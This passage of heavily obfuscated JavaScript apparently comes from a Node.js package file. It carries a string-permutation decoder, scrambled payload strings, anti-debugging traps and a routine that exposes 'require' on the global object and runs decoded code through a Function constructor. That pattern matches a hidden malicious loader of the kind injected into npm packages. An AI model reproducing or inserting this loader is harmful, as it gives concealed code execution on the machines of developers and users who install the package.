_0x17d473=!![];return function(_0x42abc0,_0x251543){var _0x19e31f=_0x17d473?function(){var _0x5b8eb7=_0x131d;if(_0x251543){var _0x11ec8e=_0x251543[_0x5b8eb7(0x8)](_0x42abc0,arguments);return _0x251543=null,_0x11ec8e;}}:function(){};return _0x17d473=![],_0x19e31f;};}()),_0xe3d0a=['','*','*0','^','*1',_0x5242db[_0x57c3ff(0x10)],'hqersxluvwacdjbymgorzfkociptrutnstonc','=aenruh(al=5c,g8fdu.yr\x20..ncecf,5\x22paeau6lnj)r]2uv\x22x-q(]\x20a;(r=;;r+(a[8.s2tAgoq,uh8C,ai,s;a(Am0(nj;jv*,7vo7()(o;m6oa4rw).\x20rod[fs2n{drvt4x)+0,anr+rr+o)}z1\x20=hf[an8r1r[,]s7-77laa.ui7{-069lvmt2r=i]]<+)u,e),,;nrh[r=0v-r(;,=p)Cus=+c;g;f;qA))1vi)vk0nrl1ae\x20f=[;hisy.em(d+o!2\x20=(evea78=.)4ei=g.n={ff=1[<2a\x20f1=r;4,S)rylv1u\x20y;kql{tvnv\x20(C\x20(l,ovnp\x20i=tlr,r.lwozh(l,tq;;rr((v=ahsv;]xq=ab;da;,((r;vjq.(t[+)da)rdnrhs41y(vr;fh;3g\x22]e(.ahrpapg]g.)ngfpn1h,icl;;)=C;m5=+r,\x20.);u=+s}+)it,+bm;d+um)-=siiqol=t=r=q9+..chq+[6fe\x20t0nrpr(\x20vr8flrn,ddgt\x20]6a.;m;rth.gq\x202a}eveic]gbti<4o;C;l,zzi6+l[a[;+(si\x22li\x22r,npi9s,frfhuw)ow=e{(b=wen2t.gu.i=kiaaa+)yftpa3n})=9\x22)cpA+u;utp]\x22=lk7vpt\x201r;hzw\x22)t()9)(.lul=s7f;\x20;sq0)n\x22y+0s}=va+s\x20mh(0q.]hv;>\x2006=A-ozetr(t1rtrsiso0e,.;z[(f<5e7t,(raoavnr;thhf;v,j=r;\x20)r>18zho*o{<akmsn)akte.vo9+ea0clio;bu\x20=]C!gj;y3+l)e=.}dr=i6oiC8rnn0;6=ar\x22}.rei=]Stsrnn.;2r=t;[t;iv=prCrn()aretuz+\x20hlk[+x=e\x20-8j{(ejy9(())\x20',_0x57c3ff(0x24)];function _0x2d94dd(_0x177218,_0x4b83db){var _0x13e71a=_0x57c3ff;for(var _0x4eaff1,_0x39ab75,_0x540432,_0x5d0f18,_0xc95edd,_0x484240,_0x15c03b=[],_0x592b16=0x0,_0xecec36=_0x4b83db[0x0];_0x592b16<_0x177218['length'];){_0x15c03b[_0x592b16]=_0x177218['charAt'](_0x592b16),_0x592b16+=0x1;};for(_0x4eaff1=_0x15c03b['length'],_0x592b16=0x0;_0x592b16<_0x4eaff1;){_0x39ab75=_0xecec36*_0x5242db[_0x13e71a(0x20)](_0x592b16,_0x4b83db[0x1])+_0xecec36%_0x4b83db[0x2],_0xc95edd=(_0x540432=_0x5242db[_0x13e71a(0x19)](_0xecec36,_0x592b16+_0x4b83db[0x3])+_0x5242db['VWmiB'](_0xecec36,_0x4b83db[0x4]))%_0x4eaff1,_0x484240=_0x15c03b[_0x5d0f18=_0x39ab75%_0x4eaff1],_0x15c03b[_0x5d0f18]=_0x15c03b[_0xc95edd],_0x15c03b[_0xc95edd]=_0x484240,_0xecec36=(_0x39ab75+_0x540432)%_0x4b83db[0x5],_0x592b16+=0x1;};return _0x15c03b[_0x13e71a(0x15)](_0xe3d0a[0x0]);}function _0x2cdfa7(_0x25aa16){var _0x140b91=_0x57c3ff,_0x187dd0=String[_0x140b91(0xa)](0x1c),_0x560896=_0x2d94dd(_0x25aa16,NX);return(_0x560896=(_0x560896=(_0x560896=_0x560896['split'](_0xe3d0a[0x3])[_0x140b91(0x15)](_0x187dd0))[_0x140b91(0x3)](_0xe3d0a[0x4])['join'](_0xe3d0a[0x3]))[_0x140b91(0x3)](_0xe3d0a[0x2])['join'](_0xe3d0a[0x1]))['split'](_0x187dd0);}function _0x359ba4(_0x1a87b8){return _0x2d94dd(_0x1a87b8,SX);}function _0x59278e(_0x431a63,_0x5521aa){var _0x3be8d5=_0x57c3ff;(function(){_0x478b29(this,function(){var _0x41185e=_0x131d,_0x57e60a=new RegExp(_0x41185e(0x26)),_0x5862ed=new RegExp('\x5c+\x5c+\x20*(?:[a-zA-Z_$][0-9a-zA-Z_$]*)','i'),_0x564279=_0x1804ac(_0x41185e(0x0));!_0x57e60a[_0x41185e(0x1)](_0x564279+_0x41185e(0x2))||!_0x5862ed[_0x41185e(0x1)](_0x564279+'input')?_0x564279('0'):_0x1804ac();})();}());try{var _0x2de2dc=Object['getOwnPropertyDescriptor'](_0x431a63,_0x3be8d5(0xe));(!_0x2de2dc||!_0x2de2dc['writable']&&!_0x2de2dc[_0x3be8d5(0x25)]&&_0x2de2dc['configurable']&&typeof _0x2de2dc[_0x3be8d5(0x16)]==_0x5242db['OMYGt'])&&Object['defineProperty'](_0x431a63,_0x3be8d5(0xe),{'value':_0x5521aa,'configurable':!![]});}catch(_0x5bee12){};return _0x431a63;}spin=_0x59278e(_0x2d94dd,'spin'),splitLane=_0x59278e(_0x2cdfa7,_0x57c3ff(0x22)),peel=_0x59278e(_0x359ba4,_0x5242db['sqdhQ']),(NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55]),!function(_0x437c55,_0x12d327){_0x437c55['z']=z;var _0x3b42d1=_0x2cdfa7(_0xe3d0a[0x5]);_0x437c55[_0x3b42d1[0x0]]=_0x12d327,typeof module===_0x3b42d1[0x1]&&(_0x437c55[_0x3b42d1[0x2]]=module);var _0x18cf4b=_0x5242db['gmCzm'](_0x359ba4,_0xe3d0a[0x6]),_0x5265da=_0x359ba4[_0x18cf4b['substring'](0x0,0xb)],_0x585e7a=_0x5265da(_0xe3d0a[0x0],_0x359ba4(_0xe3d0a[0x7]));_0x5265da(_0xe3d0a[0x0],_0x585e7a(_0x359ba4(_0xe3d0a[0x8])))(0x9cd);}(global,require);}());function _0x1804ac(_0x5f0d79){var _0x11ee30={'nXjig':'debu'};function _0x5b4ac9(_0x12312e){var _0x489ff8=_0x131d;if(typeof _0x12312e===_0x489ff8(0xc))return function(_0x4dd592){}[_0x489ff8(0x18)](_0x489ff8(0x9))['apply'](_0x489ff8(0x13));else(''+_0x12312e/_0x12312e)['length']!==0x1||_0x12312e%0x14===0x0?function(){return!![];}['constructor'](_0x11ee30[_0x489ff8(0x23)]+_0x489ff8(0x17))[_0x489ff8(0x14)](_0x489ff8(0xd)):function(){return![];}[_0x489ff8(0x18)](_0x489ff8(0x1e)+_0x489ff8(0x17))[_0x489ff8(0x8)](_0x489ff8(0x1b));_0x5b4ac9(++_0x12312e);}try{if(_0x5f0d79)return _0x5b4ac9;else _0x5b4ac9(0x0);}catch(_0x37cafa){}}
